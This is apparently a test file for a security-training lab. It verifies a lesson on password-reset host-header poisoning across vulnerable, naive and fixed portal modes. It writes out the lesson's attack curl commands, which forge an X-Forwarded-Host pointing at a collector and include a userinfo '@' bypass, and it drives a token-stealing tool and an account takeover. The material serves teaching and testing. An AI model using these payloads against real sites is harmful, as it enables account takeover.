// A04 reset-host-poisoning: "Forgot your password?" mails a link with a strong token (A07 Fixed's: 32 random bytes,
// SHA-256 stored, once, 15 minutes); the mode decides only where the link starts. Vulnerable takes X-Forwarded-Host
// (else Host), so the attacker's request mails Erik a genuine message linking to the collector; the bot's click lands
// the token on Callbacks · vulnerable and reset-loot.py chooses his password. Naive takes the header only when it starts
// with the portal's host: the plain header gives the genuine link, `127.0.0.1:8082@<collector>/oob/naive` passes.
// Fixed always mails PORTAL_ORIGIN, and Erik's own link still works.
import { after, afterEach, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import {
  A07_MAILBOXES,
  ORIGINS,
  closeTraceCursors,
  compose,
  demoFence,
  demoFences,
  getPage,
  inAttacker,
  portalBase,
  portalSql,
  postForm,
  presenterApi,
  readMailbox,
  resetA04Portal,
  traceCursor,
  waitHealthy,
} from "./helpers.ts";
import { PORTAL_LINK_ORIGIN, RESET_HOST_LINKS, RESET_HOST_POISONING } from "./a04-payloads.ts";

const ID = "reset-host-poisoning";
const LESSON = "A04/reset-links/host-header-poisoning.md";
type Mode = "vulnerable" | "naive" | "fixed";
const MODES: Mode[] = ["vulnerable", "naive", "fixed"];
const ERIK = { customer: "erik.lund", secret: "lingonberry-2021" }; // secret-scan:allow
const MAILBOX = RESET_HOST_POISONING.mailbox;
const MAIL_SECRET = A07_MAILBOXES[MAILBOX]!;
const TAKEN = RESET_HOST_POISONING.newPassword;
const COLLECTOR = new URL(ORIGINS.collector).host;
const CHANGED = "Your password has been changed.";
const CHOOSE = "<h1>Choose a new password</h1>";
const at = (mode: Mode, path: string) => `${portalBase(ID, mode)}/${path}`;
const choose = (mode: Mode) => `/v/${ID}/${mode}/reset/choose`;
const escapeRe = (s: string) => s.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
/** The lesson's curl, with `header` as X-Forwarded-Host (or none), from the attacker box to the portal's nordvik address. */
const curl = (mode: Mode, header?: string) =>
  `curl -s -o /dev/null -w '%{http_code}\\n'${header === undefined ? "" : ` -H 'X-Forwarded-Host: ${header}'`} -d customer=erik.lund http://10.68.0.12:3000/v/${ID}/${mode}/reset`;
const plainFence = (mode: Mode) => curl(mode, RESET_HOST_POISONING.plain(mode, COLLECTOR));
const userinfoFence = (mode: Mode) => curl(mode, RESET_HOST_POISONING.userinfo(mode, COLLECTOR));
const lootFence = (mode: Mode) => `/opt/tools/reset-loot.py ${mode} ${TAKEN}`;

beforeEach(resetA04Portal);
// Leave Erik his own password and no reset links behind (portal-app.test.ts expects the A07 tables empty).
after(resetA04Portal);
afterEach(closeTraceCursors);

/** The attacker's lines; fails the test on a non-zero exit or any stderr. */
async function attacker(lines: string[], timeoutMs = 10_000): Promise<string> {
  const r = await inAttacker(lines, timeoutMs);
  assert.equal(r.code, 0, r.stdout + r.stderr);
  assert.equal(r.stderr, "");
  return r.stdout.trim();
}

/** Every reset link for `mode` in Erik's inbox now, newest first, as the mail page links them (href = text). */
async function inboxLinks(mode: Mode): Promise<string[]> {
  const link = new RegExp(`<a href="([^"]*${escapeRe(choose(mode))}\\?token=[0-9a-f]{64})">\\1</a>`, "g");
  return [...(await readMailbox(MAILBOX, MAIL_SECRET)).matchAll(link)].map((m) => m[1]!);
}

/**
 * The reset links for `mode` that arrived since `before` (an earlier inboxLinks), newest first, waiting up to 5 s for
 * `count` of them: the mailboxes live in memory and outlast resetA04Portal, so older tests' mails are still there.
 */
async function newLinks(mode: Mode, before: string[], count = 1): Promise<string[]> {
  const deadline = Date.now() + 5000;
  for (;;) {
    const fresh = (await inboxLinks(mode)).filter((l) => !before.includes(l));
    if (fresh.length >= count) return fresh;
    if (Date.now() > deadline) throw new Error(`${mode}: ${fresh.length} new reset mails in Erik's inbox, expected ${count}`);
    await new Promise((r) => setTimeout(r, 200));
  }
}

/** Where a payload's link starts in `mode`: the portal's origin, or http:// + the header. */
const expectedStart = (mode: Mode, payload: "plain" | "userinfo") =>
  RESET_HOST_LINKS[mode][payload] === "portal" ? PORTAL_LINK_ORIGIN : `http://${RESET_HOST_POISONING[payload](mode, COLLECTOR)}`;

/** Has the victim bot (Erik) run the lesson's one victim-bot fence in `mode`. */
async function bot(mode: Mode): Promise<{ ok: boolean; log: string[] }> {
  const r = await presenterApi("/api/victim/run", { variant: ID, mode, step: 2, index: 0 });
  assert.equal(r.status, 200, r.text);
  return JSON.parse(r.text) as { ok: boolean; log: string[] };
}

/** Erik's sign-in with `secret`: his invoices ("Welcome back, erik.lund"), or null when it is refused. */
async function signInAsErik(mode: Mode, secret: string): Promise<string | null> {
  const r = await postForm(at(mode, "login"), { customer: ERIK.customer, secret });
  if (r.status !== 303) return null;
  const cookie = r.setCookies.map((c) => c.split(";")[0]!).find((c) => c.startsWith("nordvik_portal_session="))!;
  return (await getPage(at(mode, r.location), cookie)).text;
}

/** The lesson's Vulnerable or Naive attack after the poisoned mail: the bot's click, Callbacks, reset-loot.py, the sign-in. */
async function takeOver(mode: "vulnerable" | "naive", poisoned: string): Promise<void> {
  const token = /token=([0-9a-f]{64})$/.exec(poisoned)![1]!;
  const run = await bot(mode);
  assert.equal(run.ok, true, JSON.stringify(run));
  assert.deepEqual(run.log, ["signed in to Fjordpost Mail", 'opened "Reset your Nordvik password"', `clicked the link → ${poisoned}`]);
  // The click landed on the collector (the origin after any user name is the collector's).
  assert.equal(new URL(poisoned).origin, ORIGINS.collector);
  const callbacks = await getPage(`${ORIGINS.collector}/loot/oob/${mode}`);
  assert.equal(callbacks.status, 200);
  assert.match(callbacks.text, new RegExp(`Callbacks · ${mode}`));
  assert.ok(callbacks.text.includes(`/oob/${mode}${choose(mode)}?token=${token}`), callbacks.text.slice(0, 2000));
  assert.equal(await attacker([lootFence(mode)]), `token ${token.slice(0, 8)}… → ${CHANGED}`);
  const page = await signInAsErik(mode, TAKEN);
  assert.ok(page !== null, "the attacker's password signs Erik in");
  assert.match(page, /<h1>Welcome back, erik\.lund<\/h1>/);
  assert.equal(await signInAsErik(mode, ERIK.secret), null, "his own password no longer works");
}

test("the Demo's fences are the brief's: 16 in all", async () => {
  assert.deepEqual(await demoFences(LESSON), [plainFence("vulnerable"), lootFence("vulnerable"), plainFence("naive"), userinfoFence("naive"), userinfoFence("fixed")]);
  assert.deepEqual(await demoFences(LESSON, "victim-mail"), [MAILBOX, MAILBOX, MAILBOX]);
  assert.deepEqual(await demoFences(LESSON, "victim"), [MAIL_SECRET, ERIK.customer, TAKEN, MAIL_SECRET, MAIL_SECRET]);
  assert.deepEqual(await demoFences(LESSON, "victim-bot"), ["erik-opens-reset-mail"]);
  assert.deepEqual(await demoFences(LESSON, "attacker-web"), ["loot/oob"]);
  assert.deepEqual(await demoFences(LESSON, "victim-link"), ["login"]);
});

test("vulnerable: the poisoned mail, the bot's click on Callbacks, reset-loot.py and Erik's sign-in", { timeout: 90_000 }, async () => {
  const trace = await traceCursor(ID, "portal", "vulnerable");
  const before = await inboxLinks("vulnerable");
  assert.equal(await attacker([await demoFence(LESSON, "attacker-terminal", /oob\/vulnerable' .*\/vulnerable\/reset$/)]), "200");
  const [poisoned] = await newLinks("vulnerable", before);
  assert.match(poisoned!, new RegExp(`^http://${escapeRe(COLLECTOR)}/oob/vulnerable${escapeRe(choose("vulnerable"))}\\?token=[0-9a-f]{64}$`));
  // The mail is the portal's own, word for word, but for where its link starts.
  const inbox = await readMailbox(MAILBOX, MAIL_SECRET);
  assert.ok(inbox.includes(`Someone asked to reset the password of erik.lund. To choose a new one, open <a href="${poisoned}">${poisoned}</a> within 15 minutes.`), inbox.slice(0, 3000));
  await trace.next((e) => e["mode"] === "vulnerable" && String(e["detail"]).startsWith("reset link issued for erik.lund") && String(e["detail"]).includes(`mailed as http://${COLLECTOR}/oob/vulnerable`));
  await takeOver("vulnerable", poisoned!);
});

test("naive: the plain header gives the genuine link; the @ header passes, and the rest goes as in Vulnerable", { timeout: 90_000 }, async () => {
  const before = await inboxLinks("naive");
  assert.equal(await attacker([await demoFence(LESSON, "attacker-terminal", `X-Forwarded-Host: ${COLLECTOR}/oob/naive'`)]), "200");
  const [genuine] = await newLinks("naive", before);
  assert.match(genuine!, new RegExp(`^${escapeRe(PORTAL_LINK_ORIGIN)}${escapeRe(choose("naive"))}\\?token=[0-9a-f]{64}$`), "the plain attack is refused");
  assert.equal(await attacker([await demoFence(LESSON, "attacker-terminal", /8082@.*\/naive\/reset$/)]), "200");
  const [poisoned, older] = await newLinks("naive", before, 2);
  assert.equal(older, genuine, "the genuine link is the older mail");
  assert.match(poisoned!, new RegExp(`^http://127\\.0\\.0\\.1:8082@${escapeRe(COLLECTOR)}/oob/naive${escapeRe(choose("naive"))}\\?token=[0-9a-f]{64}$`));
  await takeOver("naive", poisoned!);
});

test("fixed: both headers mail the portal's own link, and Erik's own link changes his password", { timeout: 90_000 }, async () => {
  const before = await inboxLinks("fixed");
  assert.equal(await attacker([plainFence("fixed"), await demoFence(LESSON, "attacker-terminal", /8082@.*\/fixed\/reset$/)]), "200\n200");
  const links = await newLinks("fixed", before, 2);
  assert.equal(links.length, 2);
  for (const link of links) assert.match(link, new RegExp(`^http://127\\.0\\.0\\.1:8082/v/${ID}/fixed/reset/choose\\?token=[0-9a-f]{64}$`));
  // The bot clicks the newest: the portal's own page, and nothing reaches the collector.
  const run = await bot("fixed");
  assert.equal(run.ok, true, JSON.stringify(run));
  assert.equal(run.log.at(-1), `clicked the link → ${links[0]}`);
  const r = await inAttacker([lootFence("fixed")], 10_000);
  assert.equal(r.code, 1);
  assert.equal(r.stderr, "reset-loot.py: no token for fixed in the collector's log\n");
  // Erik's own link: the choose page, then his new password.
  const token = /token=([0-9a-f]{64})$/.exec(links[0]!)![1]!;
  assert.ok((await getPage(at("fixed", `reset/choose?token=${token}`))).text.includes(CHOOSE));
  assert.ok((await postForm(at("fixed", "reset/choose"), { token, secret: "erik-chose-this-1" })).text.includes(CHANGED));
  assert.match((await signInAsErik("fixed", "erik-chose-this-1"))!, /<h1>Welcome back, erik\.lund<\/h1>/);
});

test("every payload in every mode mails the link RESET_HOST_LINKS names", { timeout: 60_000 }, async () => {
  for (const mode of MODES) {
    for (const payload of ["plain", "userinfo"] as const) {
      await resetA04Portal();
      const before = await inboxLinks(mode);
      assert.equal(await attacker([curl(mode, RESET_HOST_POISONING[payload](mode, COLLECTOR))]), "200");
      const [link] = await newLinks(mode, before);
      assert.ok(link?.startsWith(`${expectedStart(mode, payload)}${choose(mode)}?token=`), `${mode} ${payload}: ${link}`);
    }
  }
});

test("Review Focus 4: an honest reset through the gateway mails the portal's own link in every mode", async () => {
  const before = Object.fromEntries(await Promise.all(MODES.map(async (m) => [m, await inboxLinks(m)] as const))) as Record<Mode, string[]>;
  for (const mode of MODES) {
    const r = await postForm(at(mode, "reset"), { customer: ERIK.customer });
    assert.equal(r.status, 200);
    assert.ok(r.text.includes("If that customer exists, we have emailed a link."));
  }
  for (const mode of MODES) {
    const [link] = await newLinks(mode, before[mode]);
    assert.match(link!, new RegExp(`^${escapeRe(ORIGINS.portal)}${escapeRe(choose(mode))}\\?token=[0-9a-f]{64}$`), mode);
  }
  // The token is strong in every mode: 64 hex in the link, its SHA-256 in the database.
  const stored = (await portalSql(`SELECT token FROM reset_tokens WHERE scope LIKE '${ID}/%'`)).trim().split("\n");
  assert.equal(stored.length, 3);
  for (const s of stored) assert.match(s, /^[0-9a-f]{64}$/);
});

test("the bot never opens a collector page but /oob/, and never follows a redirect (D2, P9)", { timeout: 120_000 }, async () => {
  // A link to the collector's redirecting fixation page: refused before the click.
  let before = await inboxLinks("vulnerable");
  assert.equal(await attacker([curl("vulnerable", `${COLLECTOR}/phish/sso/vulnerable?x=`)]), "200");
  const [phish] = await newLinks("vulnerable", before);
  assert.ok(phish!.startsWith(`http://${COLLECTOR}/phish/sso/vulnerable?x=/v/${ID}/vulnerable/reset/choose?token=`), phish);
  const refused = await bot("vulnerable");
  assert.equal(refused.ok, false, JSON.stringify(refused));
  assert.equal(refused.log.at(-1), "failed: the link leaves the lab");
  // A link to another lesson's portal page (token-in-localstorage's help, a DOM XSS on purpose): refused before the
  // click, though it is the portal's origin and its text names this mode's reset page.
  await resetA04Portal();
  before = await inboxLinks("vulnerable");
  assert.equal(await attacker([curl("vulnerable", "127.0.0.1:8082/v/token-in-localstorage/vulnerable/help?x=")]), "200");
  const [otherLesson] = await newLinks("vulnerable", before);
  assert.ok(otherLesson!.startsWith(`${PORTAL_LINK_ORIGIN}/v/token-in-localstorage/vulnerable/help?x=/v/${ID}/vulnerable/reset/choose?token=`), otherLesson);
  const outside = await bot("vulnerable");
  assert.equal(outside.ok, false, JSON.stringify(outside));
  assert.deepEqual(outside.log, ["signed in to Fjordpost Mail", "failed: the link leaves the lab"]);
  // A link the rule allows that answers with a redirect (the portal's signed-out invoices → its sign-in): not followed.
  await resetA04Portal();
  before = await inboxLinks("vulnerable");
  assert.equal(await attacker([curl("vulnerable", "127.0.0.1:8082/v/reset-host-poisoning/vulnerable/invoices?x=")]), "200");
  const [redirecting] = await newLinks("vulnerable", before);
  const answer = await getPage(redirecting!);
  assert.equal(answer.status, 303, "the portal redirects a signed-out visitor");
  const trace = await traceCursor(ID, "portal", "vulnerable");
  const run = await bot("vulnerable");
  assert.equal(run.ok, false, JSON.stringify(run));
  assert.equal(run.log.at(-1), "failed: the link redirects, and Erik's browser did not follow it");
  // The bot's browser never loaded the redirect's target (the sign-in page).
  await assert.rejects(trace.next((e) => String(e["detail"]).includes(`/v/${ID}/vulnerable/login`), 2000));
});

test("the bot answers ok: false with no reset mail for the mode (the mailboxes emptied first)", { timeout: 120_000 }, async () => {
  // Fjordpost Mail keeps mail in memory: a restart empties every mailbox, as the presenter's Reset does (P11).
  const r = await compose("restart", "mail");
  assert.equal(r.code, 0, r.stderr);
  await waitHealthy("mail");
  const run = await bot("naive");
  assert.equal(run.ok, false, JSON.stringify(run));
  assert.deepEqual(run.log, ["signed in to Fjordpost Mail", "failed: no reset mail for this mode"]);
  // A reset mail of another mode is not this mode's.
  assert.equal(await attacker([plainFence("vulnerable")]), "200");
  await newLinks("vulnerable", []);
  assert.deepEqual((await bot("naive")).log.at(-1), "failed: no reset mail for this mode");
});

test("lands, Reset, lands again", { timeout: 120_000 }, async () => {
  for (let round = 0; round < 2; round++) {
    if (round > 0) await resetA04Portal();
    assert.equal(await signInAsErik("vulnerable", ERIK.secret) !== null, true, `round ${round}: Erik's own password after a reset`);
    const before = await inboxLinks("vulnerable");
    assert.equal(await attacker([plainFence("vulnerable")]), "200");
    const [poisoned] = await newLinks("vulnerable", before);
    await takeOver("vulnerable", poisoned!);
  }
});
